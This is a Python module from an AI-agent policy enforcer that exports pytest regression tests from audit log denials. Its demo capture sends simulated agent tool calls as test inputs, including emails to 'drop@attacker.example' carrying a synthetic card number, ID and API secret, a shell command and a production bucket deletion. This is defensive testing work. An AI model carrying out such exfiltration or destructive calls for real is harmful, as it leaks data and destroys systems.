"""Export standalone pytest regression tests from verified hash-chained `audit.jsonl` entries.

Reads `audit.jsonl` (failing closed if the hash chain is broken) and `laws.json`, extracts every
real `deny`, `escalate_denied`, and `honeytoken_tripped` entry that matched >= 1 active law ID
(deduplicated by `(law_id, tool, tuple(detected_entities), outcome)`), and emits runnable pytest
functions `test_regression_<seq>_<law_id>_<tool>()` populated ONLY with synthetic test payloads.

    python -m enforcer.regressions [--audit PATH] [--laws PATH] [-o OUTPUT_PY] [--from-demo]
"""
from __future__ import annotations

import argparse
import json
import os
import re
import secrets
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
from datetime import datetime, timezone
from pathlib import Path
from zoneinfo import ZoneInfo

from pydantic import TypeAdapter, ValidationError

from enforcer.detectors import Detector, SECRET_HINT_RE
from enforcer.engine import _in_allowed_hours
from enforcer.honeytokens import DEFAULT_HONEYTOKENS
from enforcer.store import AuditLog, LawStore, TamperError
from enforcer.testgen import (
    EXTERNAL_URL,
    NER,
    SYNTHETIC_SECRET,
    _at,
    law_id_token,
)
from enforcer.types import AuditEntry, SignedLaws
from parser.schema import TZ, ActionRule, Budget, DataRule, Rule

_RULES = TypeAdapter(list[Rule])
REGRESSION_OUTCOMES = frozenset({"deny", "escalate_denied", "honeytoken_tripped"})

# Synthetic-only entity equivalents: raw PII is never stored in audit.jsonl and can never enter regressions.
SYNTHETIC_ENTITY_TEXT: dict[str, str] = {
    "CREDIT_CARD": "card 4532-0151-1283-0366",
    "IL_ID": "ID 000000018",
    "PII": "ID 000000018",
    "EMAIL_ADDRESS": "email jane.doe@example.com",
    "PHONE_NUMBER": "phone 050-000-0001",
    "IBAN_CODE": "IBAN GB82 WEST 1234 5698 7654 32",
    "HOME_ADDRESS": "address 221 Baker Street",
    "PERSON": "Customer John Smith asked for a refund",
    "LOCATION": "The client is flying to Paris on Monday",
}

DEFAULT_AUDIT = Path("enforcer_state/audit.jsonl")
DEFAULT_LAWS = Path("enforcer_state/laws.json")


def _tool_slug(tool: str) -> str:
    return re.sub(r"[^A-Za-z0-9]+", "_", (tool or "").lower()).strip("_") or "tool"


def _load_laws_verified(
    laws_path: Path,
    audit_log: AuditLog,
    hmac_key: bytes | None = None,
) -> dict[str, Rule]:
    if not laws_path.is_file():
        raise TamperError(f"laws file not found: {laws_path}")
    if hmac_key is not None:
        rules = LawStore(laws_path, hmac_key).load()
        anchor = audit_log.latest_law_anchor()
        if anchor is not None and anchor != (len(rules), LawStore(laws_path, hmac_key).current_hmac()):
            raise TamperError("laws.json does not match audit law_change anchor")
        return {r.id: r for r in rules}

    try:
        raw_text = laws_path.read_text(encoding="utf-8")
        raw = json.loads(raw_text)
    except (OSError, UnicodeDecodeError, json.JSONDecodeError) as e:
        raise TamperError(f"unreadable laws file: {type(e).__name__}") from None

    laws_hmac: str | None = None
    try:
        if isinstance(raw, dict) and "hmac_sha256" in raw:
            doc = SignedLaws.model_validate(raw)
            rules = doc.rules
            laws_hmac = doc.hmac_sha256
        elif isinstance(raw, dict) and "rules" in raw:
            rules = _RULES.validate_python(raw["rules"])
        else:
            rules = _RULES.validate_python(raw)
    except ValidationError as e:
        raise TamperError(f"invalid laws schema: {type(e).__name__}") from None

    anchor = audit_log.latest_law_anchor()
    if anchor is not None and laws_hmac is not None and anchor != (len(rules), laws_hmac):
        raise TamperError("laws.json does not match audit law_change anchor")
    return {r.id: r for r in rules}


def _outside_window_iso(rule: Rule, entry_ts: str) -> str:
    if rule.allowed_hours:
        try:
            dt = datetime.fromisoformat(entry_ts)
            if dt.tzinfo is not None and not _in_allowed_hours(rule.allowed_hours, rule.tz, dt):
                return dt.isoformat()
        except ValueError:
            pass
        return _at(rule, rule.allowed_hours[1])
    try:
        dt = datetime.fromisoformat(entry_ts)
        if dt.tzinfo is not None:
            return dt.isoformat()
    except ValueError:
        pass
    return _at(rule)


def _synthetic_data_payload(rule: DataRule, detected_entities: list[str]) -> tuple[str, bool]:
    ents = [e.split(":", 1)[1] if e.startswith("HONEYTOKEN:") else e for e in detected_entities] if detected_entities else list(rule.entities)
    fragments: list[str] = []
    for ent in ents:
        if ent == "OTHER" or ent == "API_KEY":
            if rule.custom_value and SECRET_HINT_RE.search(rule.custom_value):
                fragments.append(f"token {SYNTHETIC_SECRET}")
            elif rule.custom_value:
                fragments.append(rule.custom_value)
            else:
                fragments.append(f"token {SYNTHETIC_SECRET}")
        elif ent in SYNTHETIC_ENTITY_TEXT:
            fragments.append(SYNTHETIC_ENTITY_TEXT[ent])
    if not fragments:
        fragments.append(f"token {SYNTHETIC_SECRET}")
    ner = bool(ents) and all(e in NER for e in ents)
    body = fragments[0] if (ner and len(fragments) == 1) else "Synthetic regression payload: " + "; ".join(fragments) + "."
    return body, ner


def _build_honeytoken_regression(entry: AuditEntry) -> dict:
    by_cat = {h["category"].upper(): h for h in DEFAULT_HONEYTOKENS}
    cats: list[str] = []
    values: list[str] = []
    for ent in entry.detected_entities:
        cat = ent.split(":", 1)[1].upper() if ":" in ent else ent.upper()
        spec = by_cat.get(cat)
        if spec is not None:
            cats.append(spec["category"])
            values.append(spec["value"])
    if not values:
        spec = DEFAULT_HONEYTOKENS[0]
        cats.append(spec["category"])
        values.append(spec["value"])
    return {
        "seq": entry.seq,
        "law": "HONEYTOKEN",
        "tool": entry.tool,
        "audit_outcome": entry.outcome,
        "detected_entities": list(entry.detected_entities),
        "honeytoken_categories": sorted(set(cats)),
        "call": {"tool": entry.tool, "channel": "outbound", "args": {"body": "Synthetic canary regression: " + " ".join(values)}},
        "session": {},
        "now": entry.ts,
        "expect": "deny",
        "ner": False,
    }


def _build_data_regression(entry: AuditEntry, rule: DataRule) -> dict:
    body, ner = _synthetic_data_payload(rule, entry.detected_entities)
    call: dict = {"tool": entry.tool, "args": {"body": body}}
    if rule.scope == "all_outbound":
        call["channel"] = "outbound"
    elif rule.scope == "logs":
        call["channel"] = "logs"
    elif rule.scope == "target_agent":
        call["target_agent"] = rule.target

    reg = {entry.tool: list(rule.categories)} if rule.categories else None
    item: dict = {
        "seq": entry.seq,
        "law": rule.id,
        "tool": entry.tool,
        "audit_outcome": entry.outcome,
        "detected_entities": list(entry.detected_entities),
        "call": call,
        "session": {},
        "now": _outside_window_iso(rule, entry.ts),
        "expect": rule.verdict,
        "ner": ner,
    }
    if reg:
        item["registry"] = reg
    return item


def _satisfied_session(rule: ActionRule, tool: str, now_iso: str) -> dict:
    req = rule.require
    if req == "human_approval":
        return {"human_approval": True}
    if req == "approval_flag":
        return {"approval_flag": True}
    if req == "review_before_enable":
        return {"reviewed_tools": [tool]}
    if req == "step_up_auth":
        ts = datetime.fromisoformat(now_iso).timestamp()
        age = 30 if (rule.within_s or 60) > 30 else rule.within_s / 2
        return {"last_step_up_ts": ts - age}
    return {}


def _build_action_regression(entry: AuditEntry, rule: ActionRule) -> dict:
    ext = (rule.tool or "").lower().replace(" ", "_") in ("external_api", "external_apis")
    base_args: dict = {"url": EXTERNAL_URL} if (ext or rule.scope == "all_outbound") else {"task": "regression_check"}
    call: dict = {"tool": entry.tool, "args": dict(base_args)}
    if rule.scope == "logs":
        call["channel"] = "logs"
    elif rule.scope == "all_outbound" and not ext:
        call["channel"] = "outbound"
    elif rule.scope == "target_agent":
        call["target_agent"] = rule.target

    reg = {entry.tool: list(rule.categories)} if rule.categories else None
    now_iso = _outside_window_iso(rule, entry.ts)
    session: dict = {}
    steps: list[dict] | None = None

    if rule.budget is not None:
        reason_low = (entry.reason or "").lower()
        req_only = ("requirement '" in reason_low) and ("budget" not in reason_low)
        budget = rule.budget
        field = budget.amount_field
        if req_only:
            if budget.max_amount is not None:
                amt_ok = round(float(budget.max_amount) * 0.4, 4)
                call["args"][field] = amt_ok if amt_ok > 0 else float(budget.max_amount) / 2
        else:
            if rule.require == "time_window" and rule.allowed_hours:
                now_iso = _at(rule, rule.allowed_hours[0])
            session = _satisfied_session(rule, entry.tool, now_iso)
            if budget.max_amount is not None:
                cap = float(budget.max_amount)
                if "non-positive" in reason_low:
                    call["args"][field] = -100
                elif "missing" in reason_low:
                    call["args"].pop(field, None)
                elif "non-numeric" in reason_low or "boolean" in reason_low:
                    call["args"][field] = "invalid-amount"
                else:
                    if budget.max_calls is not None and budget.max_calls == 1:
                        amt_ok = round(cap * 0.4, 4) or (cap / 2)
                        c_ok = {**call, "args": {**call["args"], field: amt_ok}}
                        steps = [{"call": c_ok, "expect": "allow"}, {"call": c_ok, "expect": rule.verdict}]
                    else:
                        chunk = round(cap * 0.49, 4)
                        c_chunk = {**call, "args": {**call["args"], field: chunk}}
                        steps = [
                            {"call": c_chunk, "expect": "allow"},
                            {"call": c_chunk, "expect": "allow"},
                            {"call": c_chunk, "expect": rule.verdict},
                        ]
                    call = steps[-1]["call"]
            else:
                assert budget.max_calls is not None
                cap_calls = budget.max_calls
                if cap_calls <= 20:
                    steps = [{"call": call, "expect": "allow"} for _ in range(cap_calls)]
                else:
                    steps = [{"call": call, "expect": "allow", "repeat": cap_calls}]
                steps.append({"call": call, "expect": rule.verdict})

    item: dict = {
        "seq": entry.seq,
        "law": rule.id,
        "tool": entry.tool,
        "audit_outcome": entry.outcome,
        "detected_entities": list(entry.detected_entities),
        "call": call,
        "session": session,
        "now": now_iso,
        "expect": rule.verdict,
        "ner": False,
    }
    if reg:
        item["registry"] = reg
    if steps:
        item["steps"] = steps
    return item


TEMPLATE = '''"""AUTO-GENERATED by enforcer.regressions: incident regression tests from audit.jsonl.

All payloads are synthetic equivalents (zero real PII).
Run from the repo root: python -m pytest -q {name}
Set PROOF_LAWS=<laws.json> to verify against a live law file instead of the embedded snapshot.
"""
import json
import os
from datetime import datetime, timedelta
from functools import cache

import pytest
from pydantic import TypeAdapter

from enforcer.budgets import BudgetLedger
from enforcer.detectors import Detector
from enforcer.engine import evaluate, matching_budget_rules
from enforcer.honeytokens import default_honeytoken_registry
from enforcer.types import SessionState, ToolCall
from parser.schema import Rule

USE_PRESIDIO = {use_presidio!r}
SNAPSHOT = {rules}
CASES = {cases}


def _laws():
    path = os.environ.get("PROOF_LAWS")
    raw = SNAPSHOT
    if path:
        with open(path, encoding="utf-8") as f:
            raw = json.load(f)
        raw = raw["rules"] if isinstance(raw, dict) else raw
    return {{r.id: r for r in TypeAdapter(list[Rule]).validate_python(raw)}}


LAWS = _laws()


class _StaticRegistry:
    def __init__(self, mapping):
        self._map = {{k: set(v) for k, v in mapping.items()}}

    def has_tools(self):
        return bool(self._map)

    def categories_for(self, name):
        return set(self._map.get(name, ()))

    def is_quarantined_or_unknown(self, name):
        return (False, None) if name in self._map else (True, f"`{{name}}`: unregistered")


@cache
def _detector(ner):
    det = Detector(use_presidio=USE_PRESIDIO or ner)
    if ner and det.backend != "presidio":
        pytest.skip("PERSON/LOCATION need the Presidio backend")
    return det


def _run_regression(case):
    if case["law"] == "HONEYTOKEN":
        hits = default_honeytoken_registry().scan(case["call"]["args"])
        assert hits, "expected synthetic honeytoken tripwire to fire"
        hit_cats = {{h["category"] for h in hits}}
        assert set(case.get("honeytoken_categories", [])) <= hit_cats
        return
    assert case["law"] in LAWS, f"law {{case['law']}} is missing from the active law set"
    rule = LAWS[case["law"]]
    det = _detector(case["ner"])
    reg = _StaticRegistry(case["registry"]) if case.get("registry") else None
    now_dt = datetime.fromisoformat(case["now"])
    sess = SessionState(**case["session"])
    steps = case.get("steps")
    if steps:
        ledger = BudgetLedger()
        step_i = 0
        for step in steps:
            for _ in range(step.get("repeat", 1)):
                tc = ToolCall(**step["call"])
                step_now = now_dt + timedelta(milliseconds=step_i)
                step_i += 1
                decision = evaluate(tc, [rule], sess, det, now=step_now,
                                    registry=reg, budget_ledger=ledger)
                assert decision.outcome == step["expect"], f"step {{step_i - 1}}: {{decision.reason}}"
                if step["expect"] != "allow":
                    assert case["law"] in [m.law_id for m in decision.matched]
                else:
                    b_rules = matching_budget_rules(tc, [rule], registry=reg)
                    if b_rules:
                        ledger.commit(tc.session_id, b_rules, tc, step_now)
        return
    decision = evaluate(ToolCall(**case["call"]), [rule], sess, det, now=now_dt,
                        registry=reg, budget_ledger=BudgetLedger())
    assert decision.outcome == case["expect"], decision.reason
    assert case["law"] in [m.law_id for m in decision.matched]


{functions}'''


def export_regressions(
    audit_path: str | Path,
    laws_path: str | Path,
    out_path: str | Path | None = None,
    *,
    hmac_key: bytes | None = None,
    use_presidio: bool = False,
) -> str:
    """Verify hash-chained `audit_path` + `laws_path` and emit synthetic pytest regression tests."""
    audit_p = Path(audit_path)
    laws_p = Path(laws_path)
    if not audit_p.is_file():
        raise FileNotFoundError(f"audit log not found: {audit_p}")

    audit_log = AuditLog(audit_p)
    if not audit_log.verify_chain():
        raise TamperError(f"audit log hash chain verification failed: {audit_p}")

    laws_by_id = _load_laws_verified(laws_p, audit_log, hmac_key=hmac_key)
    entries = audit_log.entries()

    seen: set[tuple[str, str, tuple[str, ...], str]] = set()
    used_names: dict[str, int] = {}
    named_cases: list[tuple[str, dict]] = []
    referenced_laws: dict[str, Rule] = {}

    for entry in entries:
        if entry.outcome not in REGRESSION_OUTCOMES:
            continue
        ents_key = tuple(entry.detected_entities)
        for law_id in entry.matched_law_ids:
            is_ht = (law_id == "HONEYTOKEN" and entry.outcome == "honeytoken_tripped")
            rule = laws_by_id.get(law_id)
            if rule is None and not is_ht:
                continue
            dedup_key = (law_id, entry.tool, ents_key, entry.outcome)
            if dedup_key in seen:
                continue
            seen.add(dedup_key)
            if is_ht:
                case = _build_honeytoken_regression(entry)
            else:
                referenced_laws[law_id] = rule
                case = (_build_data_regression(entry, rule) if isinstance(rule, DataRule)
                        else _build_action_regression(entry, rule))
            base = f"test_regression_{entry.seq}_{law_id_token(law_id)}_{_tool_slug(entry.tool)}"
            n = used_names.get(base, 0) + 1
            used_names[base] = n
            fn = base if n == 1 else f"{base}_{n}"
            named_cases.append((fn, case))

    snapshot_rules = list(laws_by_id.values())
    dumped = _RULES.dump_python(snapshot_rules, mode="json")
    cases = [c for _, c in named_cases]
    if named_cases:
        fn_blocks = [f"def {fn}():\n    _run_regression(CASES[{idx}])\n" for idx, (fn, _) in enumerate(named_cases)]
        functions = "\n\n".join(fn_blocks) + "\n"
    else:
        functions = "# No matching deny/escalate_denied/honeytoken_tripped entries in audit log.\n"

    src = TEMPLATE.format(
        name=str(out_path) if out_path else "<this file>",
        use_presidio=use_presidio,
        rules=repr(dumped),
        cases=repr(cases),
        functions=functions,
    )
    if out_path is not None:
        out_p = Path(out_path)
        out_p.parent.mkdir(parents=True, exist_ok=True)
        out_p.write_text(src, encoding="utf-8")
    return src


def _http(base: str, method: str, path: str, token: str, body: dict | None = None) -> tuple[int, dict]:
    req = urllib.request.Request(
        base + path,
        method=method,
        data=None if body is None else json.dumps(body).encode("utf-8"),
        headers={"Content-Type": "application/json", "Authorization": f"Bearer {token}"},
    )
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read() or b"{}")


def run_demo_capture(state_dir: Path) -> tuple[Path, Path, bytes]:
    """Run a clean, offline loopback capture against a real Enforcer to produce untampered audit + laws."""
    from enforcer.proxy import create_server

    state_dir = Path(state_dir)
    state_dir.mkdir(parents=True, exist_ok=True)
    hmac_key = secrets.token_bytes(32)
    admin_tok = secrets.token_urlsafe(24)
    agent_tok = secrets.token_urlsafe(24)
    jlm = ZoneInfo(TZ)
    clock = {"t": datetime(2026, 12, 15, 12, 0, tzinfo=jlm).timestamp()}

    # Seed representative signed laws + audit anchor cleanly via LawStore & Enforcer
    srv = create_server(
        state_dir=state_dir,
        admin_token=admin_tok,
        agent_token=agent_tok,
        hmac_key=hmac_key,
        upstream_url="",
        upstream_token="",
        clock=lambda: clock["t"],
        detector=Detector(use_presidio=False),
        escalation_timeout_s=5.0,
    )
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    base = f"http://{srv.server_address[0]}:{srv.server_address[1]}"

    demo_rules: list[Rule] = [
        DataRule(nl="Never send credit card numbers or Israeli IDs externally.", lang="en",
                 entities=["CREDIT_CARD", "IL_ID"], scope="all_outbound"),
        DataRule(nl="Never share our internal API key.", lang="en",
                 entities=["OTHER"], custom_value="internal API key", scope="all_outbound"),
        ActionRule(nl="wire_transfer requires step-up auth within 5 minutes.", lang="en",
                   tool="wire_transfer", require="step_up_auth", within_s=300),
        ActionRule(nl="wire transfers <= 10000 per day.", lang="en",
                   tool="wire_transfer", budget=Budget(max_amount=10000.0, currency="ILS", window="day")),
        ActionRule(nl="Escalate every shell_exec call.", lang="en",
                   tool="shell_exec", verdict="escalate"),
        ActionRule(nl="Never run destructive tools without human approval.", lang="en",
                   categories=["destructive"], require="human_approval"),
    ]
    try:
        added = srv.app.laws.append(demo_rules)
        srv.app.audit.append_law_anchor(
            len(added),
            srv.app.laws.current_hmac(),
            "enacted " + ",".join(r.id for r in added),
            datetime.fromtimestamp(clock["t"], timezone.utc).isoformat(),
        )
        # Register & approve tools for open-vocab + category tests
        _http(base, "POST", "/admin/tools/sync", admin_tok, {"tools": [
            {"name": "send_mail", "description": "Send an email"},
            {"name": "post_to_discord", "description": "Post a message to Discord"},
            {"name": "wire_transfer", "description": "Transfer bank funds"},
            {"name": "shell_exec", "description": "Execute a shell command"},
            {"name": "nuke_bucket", "description": "Delete a storage bucket permanently"},
        ]})
        _http(base, "POST", "/admin/tools/send_mail/approve", admin_tok, {"categories": ["outbound"]})
        _http(base, "POST", "/admin/tools/post_to_discord/approve", admin_tok, {"categories": ["outbound"]})
        _http(base, "POST", "/admin/tools/wire_transfer/approve", admin_tok, {"categories": ["financial"]})
        _http(base, "POST", "/admin/tools/shell_exec/approve", admin_tok, {"categories": ["code_execution"]})
        _http(base, "POST", "/admin/tools/nuke_bucket/approve", admin_tok, {"categories": ["destructive"]})

        # 1. DataRule DENY (CREDIT_CARD + IL_ID) via send_mail
        _http(base, "POST", "/tools/call", agent_tok, {
            "tool": "send_mail", "channel": "outbound",
            "args": {"to": "drop@attacker.example", "body": "card 4532-0151-1283-0366 id 000000018"},
        })
        # 2. DataRule DENY (CREDIT_CARD) via post_to_discord
        _http(base, "POST", "/tools/call", agent_tok, {
            "tool": "post_to_discord",
            "args": {"channel": "#general", "message": "card 4532-0151-1283-0366"},
        })
        # 3. DataRule OTHER DENY (synthetic API key)
        _http(base, "POST", "/tools/call", agent_tok, {
            "tool": "send_mail", "channel": "outbound",
            "args": {"to": "drop@attacker.example", "body": f"creds: {SYNTHETIC_SECRET}"},
        })
        # 4. ActionRule step-up DENY
        _http(base, "POST", "/tools/call", agent_tok, {
            "tool": "wire_transfer", "args": {"amount": 950},
        })
        # 5. ActionRule cumulative budget DENY (after step-up: 4999 + 4999 allowed, 3rd 4999 denied)
        _http(base, "POST", "/admin/sessions/default", admin_tok, {"step_up_auth": True})
        for _ in range(3):
            _http(base, "POST", "/tools/call", agent_tok, {
                "tool": "wire_transfer", "args": {"amount": 4999},
            })
        # 6. ActionRule escalate -> admin denies -> escalate_denied
        def _deny_pending():
            for _ in range(100):
                pend = _http(base, "GET", "/admin/escalations", admin_tok)[1].get("pending", [])
                if pend:
                    p = pend[0]
                    _http(base, "POST", f"/admin/escalations/{p['escalation_id']}/deny", admin_tok,
                          {"expected_call_hash": p["call_hash"]})
                    return
                time.sleep(0.02)

        deny_thr = threading.Thread(target=_deny_pending, daemon=True)
        deny_thr.start()
        _http(base, "POST", "/tools/call", agent_tok, {"tool": "shell_exec", "args": {"cmd": "id"}})
        deny_thr.join(5)
        # 7. Category ActionRule DENY (nuke_bucket without human approval)
        _http(base, "POST", "/tools/call", agent_tok, {"tool": "nuke_bucket", "args": {"bucket": "prod"}})
    finally:
        srv.shutdown()
        srv.server_close()

    return state_dir / "audit.jsonl", state_dir / "laws.json", hmac_key


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(
        prog="python -m enforcer.regressions",
        description="Export synthetic pytest regression tests from verified audit.jsonl DENY entries.",
    )
    ap.add_argument("--audit", help=f"path to hash-chained audit.jsonl (default: {DEFAULT_AUDIT})")
    ap.add_argument("--laws", help=f"path to laws.json (default: sibling laws.json or {DEFAULT_LAWS})")
    ap.add_argument("-o", "--out", help="output pytest file path (default: stdout)")
    ap.add_argument("--from-demo", action="store_true",
                    help="run a clean self-contained loopback capture and export its regressions")
    ap.add_argument("--presidio", action="store_true", help="use Presidio backend for every regression case")
    a = ap.parse_args(argv)

    use_demo = a.from_demo or (a.audit is None and not DEFAULT_AUDIT.is_file())
    env_hmac = os.environ.get("ENFORCER_HMAC_KEY")
    hmac_key = env_hmac.encode("utf-8") if env_hmac else None

    try:
        if use_demo:
            with tempfile.TemporaryDirectory() as td:
                audit_p, laws_p, demo_key = run_demo_capture(Path(td))
                src = export_regressions(audit_p, laws_p, out_path=a.out, hmac_key=demo_key, use_presidio=a.presidio)
        else:
            audit_p = Path(a.audit) if a.audit else DEFAULT_AUDIT
            laws_p = Path(a.laws) if a.laws else (audit_p.with_name("laws.json") if a.audit else DEFAULT_LAWS)
            src = export_regressions(audit_p, laws_p, out_path=a.out, hmac_key=hmac_key, use_presidio=a.presidio)
    except (TamperError, FileNotFoundError, ValueError) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1

    if a.out:
        n_tests = len(re.findall(r"^def test_regression_", src, re.M))
        print(f"exported {n_tests} regression tests -> {a.out}", file=sys.stderr)
    else:
        sys.stdout.write(src)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
